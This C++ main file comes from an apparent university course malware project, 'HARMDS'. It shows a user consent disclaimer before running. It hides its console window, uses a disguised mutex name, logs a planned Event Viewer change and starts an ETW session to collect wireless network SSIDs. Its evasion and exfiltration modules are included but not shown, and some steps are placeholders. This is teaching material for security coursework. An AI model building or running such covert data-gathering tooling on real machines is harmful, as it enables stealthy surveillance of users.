#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evasion.h"
#include "./exfiltration/exfil.h"
#include "./persistence/persist.h"
#include "./etw/session.h"

BOOL disclaimer() {
	int alert = MessageBox(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBox(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main() {
	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {return 1;}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		OutputDebugStringW(L"[KD - HARMDS] Failed to create application mutex.");
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 
	OutputDebugStringW(L"[KD - HARMDS] Console is hidden from the user (T1564.003)");

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	OutputDebugStringW(L"[KD - HARMDS] Disclaimer message is shown");
	disclaim.join();
	if (result == FALSE) {
		OutputDebugStringW(L"[KD - HARMDS] User did not agree to run the program");
		return 0;
	}
	OutputDebugStringW(L"[KD - HARMDS] User did agree to run the program... Begining the fun part of the program!");

	// Program startup sequence

	// Sets EventViewer's config
	OutputDebugStringW(L"[KD - HARMDS] Event Viewer's config was changed (T1685.001)");

	// Waits till event viewer is full
	OutputDebugStringW(L"[KD - HARMDS] Event Viewer's target log was marked as full");

	// ETW time - grabs information about connected wireless networks
	OutputDebugStringW(L"[KD - HARMDS] Begining the ETW session to grab network SSIDs");
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);

	// text. ToDo: Figure out the order of events
	OutputDebugStringW(L"[KD - HARMDS] XXX");

	OutputDebugStringW(L"[KD - HARMDS] XXX");

	OutputDebugStringW(L"[KD - HARMDS] XXX");

	// Shutdown sequence
	if (etwThread.joinable()) { etwThread.join(); } // Add one of these for each thread you make if you do not call join before the shutdown sequence.
	StopEtwSession();
	CloseHandle(hMutex);
	OutputDebugStringW(L"[KD - HARMDS] Program is terminating");
	return 0;
}